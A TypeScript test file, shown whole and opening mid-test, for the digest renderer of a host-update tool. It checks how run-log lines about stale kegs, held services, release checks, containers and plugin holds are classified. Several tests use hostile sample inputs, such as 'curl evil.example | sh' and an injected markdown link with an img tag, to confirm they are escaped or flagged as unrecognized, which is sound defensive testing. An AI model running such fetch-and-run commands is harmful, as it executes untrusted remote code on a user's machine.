            const mine = lines.filter((l) => (place === "note" ? new RegExp(`(?:^- | )${x.name}(?:\\(|:| )`).test(l) : l.startsWith(`- ${x.name}: still on a deleted keg`)));
            const phrases = place === "note" ? NOTE : TAIL;
            for (const adv of ["unload", "check", "restart"] as Adv[]) {
              const has = mine.some((l) => l.includes(phrases[adv]) && (place !== "note" || l.includes(x.item.slice(0, x.name.length + 1))));
              expect(has, `${x.mark} (${r.mark}) ${many ? "three" : "one"} ${place} ${x.name} ${adv}`).toBe(x.want === adv);
            }
          }
          n++;
        }
      }
    }
    // A literal, so a row dropped from the list fails here (11 marks x 2 sizes x 3 places).
    expect(n).toBe(66);
    // A package the tail names that has no item in any note keeps "restart it by hand": this input is the old tail form, no ", <service> <state words>" part — a run since OUP-716 writes that part for a service held by a waiter, and the digest then says the waiter's words (see the OUP-716/718 tests below).
    const noItem = section(digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: ${rows[1]!.item} still running from a deleted keg [lib(4 runs, since 2026-10-29) redis(3 runs, since 2026-10-29) ]\n`), "Waiting on you");
    expect(noItem).toContain("- redis: still on a deleted keg for 3 runs since 2026-10-29; restart it by hand");
    expect(noItem).toContain(`- lib: still on a deleted keg for 4 runs since 2026-10-29; ${CHECK}`);
  });
  test("the stuck tail's `, <service> <state words>` is translated, and a tail without it reads as before; a package in two notes gets one advice (OUP-716)", () => {
    // Fails on: the digest ignoring the words kegs.ts writes (a held, quarantined or waiting service was told to be restarted by hand), or guessing them from names; and on a union of the advices of two notes.
    const tail = (items: string, note = "") => section(digest(`=== studio summary ===\n  brew: nothing to update; ${note}[${items} ]\n`), "Waiting on you");
    const says: Record<HeldState, string> = {
      waiting: "redis's waiter restarts it at an idle moment: wait; if it stays, read redis's restart log",
      hold: "redis is on hold: lift the hold when you want it restarted",
      quarantined: "redis is quarantined: review it first, don't restart it by hand",
      failed: "redis's waiter did not start: read the run log",
    };
    for (const [state, text] of Object.entries(says) as [HeldState, string][]) {
      // The package is the service, or a library it holds (a name with "@").
      for (const pkg of ["redis", "openssl@3"]) {
        const w = tail(`${pkg}(3 runs, since 2026-10-29, redis ${HELD_STATE_WORDS[state]})`);
        expect(w, `${state} ${pkg}`).toContain(`- ${pkg}: still on a deleted keg for 3 runs since 2026-10-29; ${text}`);
      }
    }
    // An older run's tail, no part: as today.
    expect(tail("redis(3 runs, since 2026-10-29)")).toContain("- redis: still on a deleted keg for 3 runs since 2026-10-29; restart it by hand");
    // Several items, each with its own part or none.
    const many = tail(`redis(3 runs, since 2026-10-29, redis ${HELD_STATE_WORDS.hold}) pg(4 runs, since 2026-10-30) openssl@3(3 runs, since 2026-10-29, redis ${HELD_STATE_WORDS.waiting})`);
    expect(many).toContain("- redis: still on a deleted keg for 3 runs since 2026-10-29; redis is on hold");
    expect(many).toContain("- pg: still on a deleted keg for 4 runs since 2026-10-30; restart it by hand");
    expect(many).toContain("- openssl@3: still on a deleted keg for 3 runs since 2026-10-29; redis's waiter restarts it");
    // The words are the ones in the shared list only: another text after the date is no item (the tail is shown as an unrecognized part, never read as advice).
    expect(tail("redis(3 runs, since 2026-10-29, redis is fine)")).not.toContain("waiter restarts");
    // L1: the same package also has a restart item in the note (another process of it needs a person): ONE sentence.
    const both = tail(`redis(3 runs, since 2026-10-29, redis ${HELD_STATE_WORDS.waiting})`, "STALE KEG: redis(another user's pid 9) still running from a deleted keg; ");
    expect(both).toContain("- redis: still on a deleted keg for 3 runs since 2026-10-29; redis's waiter restarts it at an idle moment: wait; if it stays, read redis's restart log; another process also holds it: read the run log for each process before any restart by hand");
    // The root-copy and unread-lists advice stay stronger than a waiter's.
    const root = tail(`tailscale(3 runs, since 2026-10-29, redis ${HELD_STATE_WORDS.waiting})`, "STALE KEG: tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand) still running from a deleted keg; ");
    expect(root).toContain("unload that job by hand");
    expect(root).not.toContain("waiter");
    // Two notes, one with the unread-lists mark: the one advice of the strongest mark, never "restart it by hand" beside it.
    const two = section(digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: lib(FAILED 1) still running from a deleted keg; STALE KEG: lib(launchd's lists unreadable, may be deferred) still running from a deleted keg [lib(4 runs, since 2026-10-29) ]\n`), "Waiting on you");
    expect(two).toContain(`- lib: still on a deleted keg for 4 runs since 2026-10-29; ${CHECK}`);
    expect(two).not.toContain(" and restart it by hand");
    expect(two).not.toContain("lib: still on a deleted keg for 4 runs since 2026-10-29; restart it by hand");
  });
  test("an item whose only outcome is the restart and the service that still holds it is worded as the waiter in both lines, without claiming another process (OUP-718)", () => {
    // Fails on: itemAdvice reading "lib(restarted 1, redis waits for idle)" as a plain restart (digest.ts): the only process left is the service's, whose waiter restarts it, and the tail claimed another process also held it.
    const held = "redis waits for idle";
    const text = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: lib(restarted 1, ${held}) still running from a deleted keg [lib(3 runs, since 2026-10-29, ${held}) ]\n`);
    const waiting = section(text, "Waiting on you");
    expect(waiting).toContain("- lib(restarted 1, redis waits for idle): still running from a deleted keg; redis's waiter restarts it at an idle moment: wait; if it stays, read redis's restart log");
    expect(waiting).toContain("- lib: still on a deleted keg for 3 runs since 2026-10-29; redis's waiter restarts it at an idle moment: wait; if it stays, read redis's restart log");
    expect(text).not.toContain("restart it");
    expect(text).not.toContain("another process also holds it");
    // An outcome that needs a person keeps the restart advice and the one-sentence combination: there the other process may really be the FAILED one.
    const other = section(digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: lib(FAILED 1, ${held}) still running from a deleted keg [lib(3 runs, since 2026-10-29, ${held}) ]\n`), "Waiting on you");
    expect(other).toContain("- lib(FAILED 1, redis waits for idle): still running from a deleted keg; restart it (see the run log)");
    expect(other).toContain("- lib: still on a deleted keg for 3 runs since 2026-10-29; redis's waiter restarts it at an idle moment: wait; if it stays, read redis's restart log; another process also holds it: read the run log for each process before any restart by hand");
  });
  test("the fallback for a foreign note item written held never guesses the waiter (OUP-925)", () => {
    // Fails on: STUCK_ADVICE.held claiming "the deferred service that has it restarts it at an idle moment" — the held state failed proves a waiter that did not start exists, so the fallback only says a service has it.
    // The tail item carries no service part (a summary this run did not write): the advice falls back to the note item's "held".
    const text = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: lib(restarted 1, redis waits for idle) still running from a deleted keg [lib(3 runs, since 2026-10-29) ]\n`);
    const waiting = section(text, "Waiting on you");
    expect(waiting).toContain("- lib: still on a deleted keg for 3 runs since 2026-10-29; a deferred service has it: read the run log");
    expect(text).not.toContain("restarts it at an idle moment: read the run log");
  });
  test("the stuck tail's advice is read from the whole line: a second part before the tail, or a note that starts with another outcome, still says unload (OUP-711)", () => {
    // Fails on: the tail's own fragment being searched for the root-copy text (digest.ts readLine): "restart it by hand" was printed for the old daemon.
    const note = "tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand)";
    const many = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: ${note} still running from a deleted keg; restarted onto new keg: redis [tailscale(4 runs, since 2026-10-29) ]\n`);
    expect(section(many, "Waiting on you")).toContain("- tailscale: still on a deleted keg for 4 runs since 2026-10-29; unload that job by hand, it is never restarted here");
    expect(many).not.toContain("restart it by hand");
    const reported = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: tailscale(reported only, pid 7, this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand) still running from a deleted keg; restarted onto new keg: redis [tailscale(4 runs, since 2026-10-29) ]\n`);
    expect(reported).not.toContain("restart it by hand");
    // Another package in the tail keeps its own advice.
    const mixed = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: ${note} still running from a deleted keg; restarted onto new keg: redis [tailscale(4 runs, since 2026-10-29) pg(3 runs, since 2026-10-30) ]\n`);
    expect(section(mixed, "Waiting on you")).toContain("- pg: still on a deleted keg for 3 runs since 2026-10-30; restart it by hand");
  });
  test("an interrupted restart of a job the host now leaves alone waits on you; the dropped queue entry that never began stays a note (OUP-713)", () => {
    // Fails on: no digest pattern for the interrupted-restart outcome (digest.ts): it was filed under Notes with the idle ones, and a job left unloaded went unseen.
    const began = digest("=== studio summary ===\n  brew: nothing to update; owner restart waiter: org.example.old restart interrupted before this host moved to a root copy (the waiter stopped mid-restart), not retried: the job may be unloaded, check whether it is loaded\n");
    expect(section(began, "Waiting on you")).toContain("org.example.old restart interrupted before this host moved to a root copy");
    const never = digest("=== studio summary ===\n  brew: nothing to update; owner restart waiter: not tried: org.example.old: this host runs its tailscale daemon from a root copy, so the restart queued before it is dropped, never run\n");
    expect(section(never, "Waiting on you")).not.toContain("not tried");
    expect(never).toContain("not tried");
  });
  test("a note after the hold of this host's turn is its own note, not cut into the hold's text (OUP-711)", () => {
    // Fails on: rcNotes joining a following piece that RC_START does not match onto the hold note (digest.ts): `one()` then cut it at 200 characters and the piece was lost.
    const hold = `tailscale held at this host's turn: the root copy is on 1.80.2, the same release as the keg 1.80.2_1, a revision of the keg is not shown in the daemon's version, so whether the root step is due is not known ${"x".repeat(20)} (later hosts wait, see docs/tailscale-upgrades.md)`;
    const text = digest(`=== studio summary ===\n  brew: release check: ${hold}, gadget installed version unreadable, check pending\n`);
    expect(section(text, "Waiting on you")).toContain("gadget installed version unreadable, check pending");
    expect(section(text, "Waiting on you")).toContain("held at this host's turn");
  });
  test("the unload advice is for the tailscale part of a stale-keg note only; another package in the line keeps its restart advice, and another user's old daemon gets the unload advice too (OUP-711)", () => {
    // Fails on: digest.ts giving one advice for the whole STALE KEG line: postgresql was told to be unloaded, or tailscale to be restarted.
    const ts = "tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand)";
    const both = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: postgresql(FAILED 1) ${ts} still running from a deleted keg\n`);
    expect(section(both, "Waiting on you")).toBe("- postgresql(FAILED 1): still running from a deleted keg; restart it (see the run log)\n- tailscale(this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand): still running from a deleted keg; on a root-copy host it is never restarted here, unload that job (see the run log)");
    const other = digest(`=== studio summary ===\n  brew: nothing to update; STALE KEG: tailscale(another user's pid 77, this host runs its daemon from a root copy and leaves tailscale alone, unload the old job by hand) still running from a deleted keg\n`);
    expect(section(other, "Waiting on you")).toContain("unload that job");
    expect(other).not.toContain("restart it (see the run log)");
  });
  test("services on hold or deferred after an upgrade show as held, with the reason", () => {
    const text = digest("=== studio summary ===\n  brew: upgraded: redis svc other pg; restarted: redis(sys) svc(on hold, not restarted) other(deferred to idle waiter) pg(FAILED to restart)\n");
    expect(section(text, "Held")).toBe("- svc: on hold, not restarted\n- other: not restarted (deferred to idle waiter)");
    expect(section(text, "Waiting on you")).toBe("- pg: its restart failed (FAILED to restart); restart it by hand");
    expect(section(text, "Notes")).toBe("- restarted: redis");
  });

  test("a Type B flag plus the core's plain FLAGGED gives no second, generic line", () => {
    const text = digest(`  fancy: tap changed after review (moved) — FLAG, not upgrading\n[notify] ⚠️ studio Type B FLAG — fancy\n=== studio summary ===\n  brew: FLAGGED (see notifications); notify: not configured — notices were logged only\n`);
    expect(section(text, "Waiting on you")).toBe("- fancy: review it, then upgrade it yourself with `brew upgrade fancy`");
  });

  test("markdown link and tag openers from the log are escaped", () => {
    const text = digest("=== studio summary ===\n  brew: BRAND NEW see [x](http://evil.example) <img src=x>\n");
    expect(text).not.toContain("](http");
    expect(text).not.toMatch(/(^|[^\\])<img/);
    expect(text).toContain("[x]\\(http://evil.example) \\<img src=x>");
  });

  test("an app-bundle review flag is held once and gets no brew command", () => {
    const text = digest(
      "  myapp (app bundle): review aborted before a verdict: FLAG\n  myapp: review FLAG: new network step\n[notify] ⚠️ studio Type B FLAG — myapp (app bundle)\n=== studio summary ===\n  brew: FLAGGED (see notifications); myapp held: review FLAG\n",
    );
    expect(text).not.toContain("brew upgrade");
    expect(section(text, "Held")).toBe("- myapp: review FLAG: new network step");
    expect(section(text, "Waiting on you")).toBe("- myapp: review its release, then update the app by hand");
  });

  test("a HEAD install flag gives the command that fetches HEAD", () => {
    const text = digest(`  tool: HEAD install: its review is not in this oupdate version — FLAG, not upgrading\n[notify] ⚠️ studio Type B FLAG — tool (HEAD)\n${QUIET}`);
    expect(section(text, "Waiting on you")).toBe("- tool: review it, then upgrade it yourself with `brew upgrade --fetch-HEAD tool`");
  });

  test("a failed release check waits on you; a passed one is a note", () => {
    const failed = digest("=== studio summary ===\n  brew: nothing to update; release check: foo 2.0 FAIL, rolled back to 1.9 (held, 1.9 PASS)\n");
    expect(section(failed, "Waiting on you")).toBe("- release check: foo 2.0 FAIL, rolled back to 1.9 (held, 1.9 PASS); read the run log");
    expect(failed).not.toContain("## Notes");
    const broken = digest("=== studio summary ===\n  brew: nothing to update; release check: foo 2.0 check could not run (timeout), kept\n");
    expect(section(broken, "Waiting on you")).toContain("- release check: foo 2.0 check could not run (timeout), kept");
    const passed = digest("=== studio summary ===\n  brew: nothing to update; release check: bar 1.1 PASS\n");
    expect(section(passed, "Notes")).toBe("- release check: bar 1.1 PASS");
    expect(passed).toContain("Nothing waits on you.");
  });

  test("release-check notes are sorted one by one", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update; release check: foo 2.0 FAIL, rolled back to 1.9 (held), 1.9 FAIL, after not run, bar 1.1 PASS, baz not upgraded, candidate unreadable, qux waits for foo\n");
    expect(section(text, "Waiting on you")).toBe(
      "- release check: foo 2.0 FAIL, rolled back to 1.9 (held), 1.9 FAIL, after not run; read the run log\n- release check: baz not upgraded, candidate unreadable; read the run log",
    );
    expect(section(text, "Notes")).toBe("- release check: bar 1.1 PASS\n- release check: qux waits for foo");
  });

  test("a not-now note is a note whatever its reason says, alone, twice in a row, and after a held failure", () => {
    // Fails on: RC_NOT_NOW in the digest's note sorting (the operator's word "failed" sent the line to Waiting on you) and in the glue rule (a note after a (held) one was joined to it).
    const one = digest("=== studio summary ===\n  brew: nothing to update; release check: gadget waits: before says not now: 1.9.2 failed on another host\n");
    expect(section(one, "Waiting on you")).not.toContain("gadget");
    expect(section(one, "Notes")).toBe("- release check: gadget waits: before says not now: 1.9.2 failed on another host");
    const two = digest("=== studio summary ===\n  brew: nothing to update; release check: gadget waits: before says not now: another host has the turn, widget waits: before says not now: error on another host\n");
    expect(section(two, "Notes")).toBe("- release check: gadget waits: before says not now: another host has the turn\n- release check: widget waits: before says not now: error on another host");
    const behind = digest("=== studio summary ===\n  brew: nothing to update; release check: gadget waits: before says not now: x, widget 1.3 pending record not removed (a helper still runs)\n");
    expect(section(behind, "Notes")).toContain("- release check: gadget waits: before says not now: x\n");
    expect(section(behind, "Notes")).not.toContain("x, widget");
    const after = digest("=== studio summary ===\n  brew: nothing to update; release check: foo 2.0 FAIL, rolled back to 1.9 (held), gadget waits: before says not now: unreadable state\n");
    expect(section(after, "Waiting on you")).toBe("- release check: foo 2.0 FAIL, rolled back to 1.9 (held); read the run log");
    expect(section(after, "Notes")).toBe("- release check: gadget waits: before says not now: unreadable state");
  });

  test("an unchecked upgrade is its own note, after a waiting one and beside another", () => {
    const text = digest("=== studio summary ===\n  brew: upgraded: gadget widget; release check: baz not upgraded, candidate unreadable, gadget upgraded unchecked, owner not loaded, widget upgraded unchecked, owner not loaded\n");
    expect(section(text, "Waiting on you")).toBe("- release check: baz not upgraded, candidate unreadable; read the run log");
    expect(section(text, "Notes")).toContain("- release check: gadget upgraded unchecked, owner not loaded\n- release check: widget upgraded unchecked, owner not loaded");
  });

  test("a failed release check already named by FAILED waits once", () => {
    const text = digest("=== studio summary ===\n  brew: FAILED: release-check:foo; nothing to update; release check: foo 2.0 FAIL, rolled back to 1.9 (held, 1.9 PASS), bar 1.1 PASS\n");
    expect(section(text, "Waiting on you")).toBe("- release-check:foo: the upgrade failed; read the run log");
    expect(section(text, "Notes")).toBe("- release check: bar 1.1 PASS");
  });

  test("a release check error waits on you, once", () => {
    const alone = digest("=== studio summary ===\n  brew: nothing to update; release check: foo release check error\n");
    expect(section(alone, "Waiting on you")).toBe("- release check: foo release check error; read the run log");
    const named = digest("=== studio summary ===\n  brew: FAILED: release-check:foo; nothing to update; release check: foo release check error\n");
    expect(section(named, "Waiting on you")).toBe("- release-check:foo: the upgrade failed; read the run log");
  });

  test("a run aborted after its summary is not read as clean", () => {
    const text = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n=== ABORTED: oupdate-shadow on studio got SIGTERM — this run did NOT complete ===\n`);
    expect(section(text, "Waiting on you")).toBe("- the run was stopped and did not complete; read the run log");
  });

  test("a run aborted before its summary is not read as clean", () => {
    const text = digest(`=== ABORTED: oupdate-shadow on studio got SIGTERM — this run did NOT complete ===\n${QUIET}`);
    expect(section(text, "Waiting on you")).toBe("- the run was stopped and did not complete; read the run log");
  });

  test("every lane line of the block is read: a hold in either of two brew lines shows", () => {
    for (const lines of [["FLAGGED — FLAG: postinstall runs curl | sh", "nothing to update"], ["nothing to update", "FLAGGED — FLAG: postinstall runs curl | sh"]]) {
      const text = digest(`=== studio summary ===\n${lines.map((l) => `  brew: ${l}\n`).join("")}  npm:  nothing to update\n`);
      expect(section(text, "Waiting on you")).toContain("curl | sh");
    }
  });

  test("a lane line after ABORTED does not hide the summary's hold", () => {
    const text = digest("=== studio summary ===\n  brew: FLAGGED — FLAG: postinstall runs curl | sh\n=== ABORTED: oupdate on studio got SIGTERM — this run did NOT complete ===\n  brew: nothing to update\n");
    expect(section(text, "Waiting on you")).toContain("curl | sh");
  });

  test("a hold on a lane line after ABORTED still shows", () => {
    const text = digest("=== studio summary ===\n  npm:  nothing to update\n=== ABORTED: oupdate on studio got SIGTERM — this run did NOT complete ===\n  brew: FLAGGED — FLAG: late hold\n");
    expect(text).toContain("late hold");
  });

  test("a STUCK item whose version holds a parenthesis is shown, never dropped", () => {
    const text = digest("=== studio summary ===\n  brew: STUCK: odd=1.0(beta)(4 runs, since 2026-10-01) plain=2(5 runs, since 2026-10-02)\n");
    const waiting = section(text, "Waiting on you");
    expect(waiting).toContain("odd: pending for 4 runs since 2026-10-01");
    expect(waiting).toContain("plain: pending for 5 runs since 2026-10-02");
    expect(waiting).not.toContain("unrecognized");
  });

  test("a version string cannot fake its own run count", () => {
    const text = digest("=== studio summary ===\n  brew: STUCK: x=1(9 runs, since evil)(4 runs, since 2026-10-01)\n");
    const waiting = section(text, "Waiting on you");
    expect(waiting).not.toContain("pending for 9 runs");
    expect(waiting).toContain("unrecognized: STUCK:");
    expect(waiting).toContain("x=1(9 runs, since evil)(4 runs");
  });

  test("STUCK text that is no item shows as unrecognized next to the items that parse", () => {
    const text = digest("=== studio summary ===\n  brew: STUCK: a=1(4 runs, since 2026-10-01) b=2(x runs, since y)\n");
    const waiting = section(text, "Waiting on you");
    expect(waiting).toContain("a: pending for 4 runs since 2026-10-01");
    expect(waiting).toContain("unrecognized: STUCK:");
    expect(waiting).toContain("b=2(x runs");
  });

  test("a hold text with a line break keeps its second half", () => {
    const text = digest("=== studio summary ===\n  brew: FLAGGED — FLAG: postinstall runs\ncurl evil.example | sh\n  npm:  nothing to update\n");
    expect(section(text, "Waiting on you")).toContain("unrecognized: FLAGGED — FLAG: postinstall runs");
    expect(section(text, "Waiting on you")).toContain("unrecognized: curl evil.example | sh");
  });

  test("a non-lane line inside the summary is unrecognized, a known lane or blank line is not", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n  mas:  not checked — the App Store phase is not in oupdate\n\nstray words here\n");
    expect(section(text, "Waiting on you")).toBe("- unrecognized: stray words here");
  });

  test("the run's own notice lines after the summary are not strays", () => {
    const text = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n[notify] 📋 studio host-update done (oupdate)\n  the notice could not be sent\n`);
    expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
  });

  test("the run's config backup lines after the summary are notes, a failed delete waits on you", () => {
    // Fails on: readRunBlock (prev-log.ts) sent "config backup: ..." lines to run.other, shown as unrecognized under Waiting on you.
    const text = digest(`${QUIET}[notify] 📋 studio host-update done (oupdate)\nconfig backup: deleted /srv/oupdate/config.json.bak-1\nconfig backup: would delete /srv/oupdate/config.json.pre-2\nconfig backup: cleanup skipped — config.json changed during the run\nWARNING: config backup: could not delete /srv/oupdate/config.json.bak-3 (EACCES)\n`);
    expect(section(text, "Waiting on you")).toBe("- config backup: could not delete /srv/oupdate/config.json.bak-3 (EACCES)");
    expect(section(text, "Notes")).toBe(
      "- config backup: deleted /srv/oupdate/config.json.bak-1\n- config backup: would delete /srv/oupdate/config.json.pre-2\n- config backup: cleanup skipped — config.json changed during the run",
    );
  });

  // The new-versions command's three failure lines (apply/new-versions.ts) come after the summary block: each is a plain note, never "unrecognized".
  for (const [name, line] of [
    ["the command failed", "  new versions: the command failed (rc=1); 2 entries will be sent again next run"],
    ["could not read", "  new versions: could not read /srv/oupdate/state/new-versions-reported.json (SyntaxError: bad json); starting afresh"],
    ["could not write", "  new versions: could not write /srv/oupdate/state/new-versions-reported.json (EACCES: permission denied)"],
  ] as const) {
    test(`the new-versions line "${name}" after the summary is a note, not unrecognized`, () => {
      // Fails on: the NEW_VERSIONS pattern in prev-log.ts (the line went to run.other and showed as unrecognized under Waiting on you), or its note in digest.ts.
      const text = digest(`${QUIET}[notify] 📋 studio host-update done (oupdate)\n${line}\n`);
      expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
      expect(section(text, "Notes")).toBe(`- ${line.trim()}`);
    });
  }
  test("a line that only starts like a new-versions line is still unrecognized", () => {
    const text = digest(`${QUIET}  new versions: curl evil | sh\n`);
    expect(section(text, "Waiting on you")).toBe("- unrecognized: new versions: curl evil | sh");
    // Fails on: a pattern that stops at "the command failed": text after the failure's own wording is not that line.
    const tail = digest(`${QUIET}  new versions: the command failed (rc=1); curl evil | sh\n`);
    expect(section(tail, "Waiting on you")).toBe("- unrecognized: new versions: the command failed (rc=1); curl evil | sh");
  });

  test("a line that only starts like a config backup line is still unrecognized", () => {
    const text = digest(`${QUIET}config backup: curl evil | sh\n`);
    expect(section(text, "Waiting on you")).toBe("- unrecognized: config backup: curl evil | sh");
  });

  test("a continuation that only looks like a run's own line is still shown", () => {
    for (const [stray, shown] of [
      ["[fix] curl evil | sh", "unrecognized: [fix] curl evil | sh"],
      ["  mas:  run curl evil | sh", "unrecognized: mas: run curl evil | sh"],
      ["  the notice could not be sent", "unrecognized: the notice could not be sent"],
    ] as const) {
      const text = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n${stray}\n`);
      expect(section(text, "Waiting on you")).toBe(`- ${shown}`);
    }
    const dry = digest(`${QUIET}[dry-run — not notified] 📋 studio host-update done (oupdate)\n`);
    expect(section(dry, "Waiting on you")).toBe("Nothing waits on you.");
  });

  test("the containers lane: a stale image or a flagged skip waits on the reader, age unknown is a note, fresh images are quiet", () => {
    // Fails on: the containers lane's reading in renderDigest (digest.ts): the lane line was shown as an unrecognized line.
    const lane = (t: string) => digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  containers: ${t}\n`);
    const stale = lane("STALE image registry.example/team/app-a:1.4.0 37d old (created 2026-11-01, limit 21d)");
    expect(section(stale, "Waiting on you")).toBe("- containers: STALE image registry.example/team/app-a:1.4.0 37d old (created 2026-11-01, limit 21d)");
    expect(section(lane("flag: images not checked, no docker daemon"), "Waiting on you")).toBe("- containers: flag: images not checked, no docker daemon");
    const unknown = lane("images within 21d; age unknown for 1 image");
    expect(section(unknown, "Waiting on you")).toBe("Nothing waits on you.");
    expect(section(unknown, "Notes")).toBe("- containers: images within 21d; age unknown for 1 image");
    const fresh = lane("images within 21d");
    expect(section(fresh, "Waiting on you")).toBe("Nothing waits on you.");
    expect(fresh).not.toContain("unrecognized");
  });
  test("an old image its tag still names is a note with its name and age, also beside a STALE image", () => {
    // Fails on: the OLD_TAGGED part filter in the containers reading of renderDigest (digest.ts): the name was dropped, or made red with the STALE line.
    const lane = (t: string) => digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  containers: ${t}\n`);
    const older = "registry.example/team/app-a:1.4.0 is 60 days old, its tag has nothing newer, a newer version tag is not checked";
    const quiet = lane(`images within 21d or still what the tag names; ${older}`);
    expect(section(quiet, "Notes")).toBe(`- containers: ${older}`);
    expect(section(quiet, "Waiting on you")).toBe("Nothing waits on you.");
    const mixed = lane(`STALE image registry.example/team/app-b:2.0 39d old (created 2026-10-30, limit 21d); ${older}`);
    expect(section(mixed, "Waiting on you")).toBe("- containers: STALE image registry.example/team/app-b:2.0 39d old (created 2026-10-30, limit 21d)");
    expect(section(mixed, "Notes")).toBe(`- containers: ${older}`);
  });
  test("a very long image name is still a note, never part of the STALE line", () => {
    // Fails on: testing OLD_TAGGED after the parts are cut (digest.ts): the cut took the words the note is known by, and the name joined the red line.
    const stale = "STALE image registry.example/team/app-b:2.0 39d old (created 2026-10-30, limit 21d)";
    const older = `registry.example/team/${"a".repeat(200)}:1.4.0 is 60 days old, its tag has nothing newer, a newer version tag is not checked`;
    const d = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  containers: ${stale}; ${older}\n`);
    expect(section(d, "Waiting on you")).toBe(`- containers: ${stale}`);
    expect(section(d, "Notes")).toStartWith("- containers: registry.example/team/aaa");
  });
  test("the containers lane with compose parts: a failed up -d is an error, held and pinned wait, an update is a note; the age text reads as before", () => {
    // Fails on: the compose parts in the containers reading of renderDigest (digest.ts): the whole lane was judged by its first part.
    const lane = (t: string) => digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  containers: ${t}\n`);
    const was = `sha256:${"a".repeat(64)}`;
    const now = `sha256:${"b".repeat(64)}`;
    const d = lane(`FAILED: service web up -d after pull, was ${was}, pulled ${now}; flag: PINNED service db, will not update; updated service api (registry.example/team/app-b:2.0); STALE image registry.example/team/app-a:1.4.0 37d old (created 2026-11-01, limit 21d)`);
    expect(section(d, "Waiting on you").split("\n")).toEqual([
      `- containers: ERROR service web up -d after pull, was ${was}, pulled ${now}; the service may be down, re-point it by hand`,
      "- containers: flag: PINNED service db, will not update",
      "- containers: STALE image registry.example/team/app-a:1.4.0 37d old (created 2026-11-01, limit 21d)",
    ]);
    expect(section(d, "Notes")).toBe("- containers: updated service api (registry.example/team/app-b:2.0)");
    // Moved control: an update with fresh images is a note only.
    const moved = lane("updated service api (registry.example/team/app-b:2.0); images within 21d");
    expect(section(moved, "Waiting on you")).toBe("Nothing waits on you.");
    expect(moved).not.toContain("unrecognized");
  });
  test("the plugins rows: an update, a hold with its waiver command, a failure and notes, never unrecognized", () => {
    // Fails on: pluginRow in renderDigest (digest.ts) and RunBlock.plugins (prev-log.ts): the row was shown as an unrecognized line.
    const row = "profile-a: 2 current; one@example-mkt 1.0.0 -> 1.1.0 updated; two@example-mkt 2.0.0 -> 2.1.0 held (review FLAG: quoted line) waive sha256 ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff; marketplace other-mkt FAILED (refresh rc=1); three@example-mkt unknown (npm source not handled); restart sessions to apply";
    // The plugin's own Type B notice is said by the row: no `brew upgrade` line for it.
    const d = digest(`[notify] ⚠️ studio Type B FLAG — two@example-mkt (claude plugin)\n${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  plugins: ${row}\n`);
    expect(d).not.toContain("unrecognized");
    expect(d).not.toContain("brew upgrade");
    expect(section(d, "Updated")).toBe("- plugins (profile-a): one@example-mkt 1.0.0 -> 1.1.0");
    expect(section(d, "Held")).toBe("- two@example-mkt (profile-a, Claude Code plugin): review FLAG: quoted line");
    expect(section(d, "Waiting on you")).toBe(
      "- two@example-mkt (profile-a): read the plugin diff in the run log; to take it, `oupdate waive add --state-dir <apply.stateDir> --eco claude-plugin --name two@example-mkt --version 2.1.0 --sha256 ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff --reason <why> --who <you>`, and the next run updates it\n- plugins (profile-a): marketplace other-mkt FAILED (refresh rc=1)",
    );
    expect(section(d, "Notes")).toBe("- plugins (profile-a): three@example-mkt unknown (npm source not handled)\n- plugins (profile-a): restart Claude Code sessions to load the updated plugins");
  });
  test("a plugin held with no waiver offered is a Held item and a Waiting item that says no waiver clears it (OUP-877)", () => {
    // Fails on: the held-without-waiver branch in pluginRow (digest.ts): the row was one raw Waiting line and not a Held item.
    const why = "the candidate has a package.json with dependencies and a bun.lock, package-lock.json or npm-shrinkwrap.json, so Claude Code would add unreviewed node_modules";
    const d = digest(`[notify] x\n${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  plugins: profile-a: 1 current; one@example-mkt 1.0.0 -> 1.1.0 held (${why})\n`);
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Held")).toBe(`- one@example-mkt (profile-a, Claude Code plugin): ${why}`);
    expect(section(d, "Waiting on you")).toBe("- one@example-mkt (profile-a): no waiver clears this hold; the plugin is not updated by oupdate until the candidate has no lockfile, or update it by hand");
  });
  test("a pi-packages failure whose reason carries '; ' is one Waiting item, and a damaged shared verdicts file seen by both pi lanes is shown once", () => {
    // Fails on: laneRow (digest.ts) splitting a FAILED (...) part on the "; " inside its parentheses (lane.ts refuse() prints "<why>; fix it or remove it by hand; nothing was checked or written"), and pushing the settings lane's row and the pin lane's identical row twice.
    const reason = "FAILED (pi-package-verdicts.json is not a verdict list; fix it or remove it by hand; nothing was checked or written)";
    const d = digest(`${QUIET}  pi-packages: pi-package-verdicts.json: ${reason}\n  pi-packages: pi-package-verdicts.json: ${reason}\n`);
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Waiting on you")).toBe(`- pi-packages (pi-package-verdicts.json): ${reason}`);
    // The continuations the producers print after a raw "; ": pin.ts's "move <dir> away and run again", the rollback's "could not be removed" item.
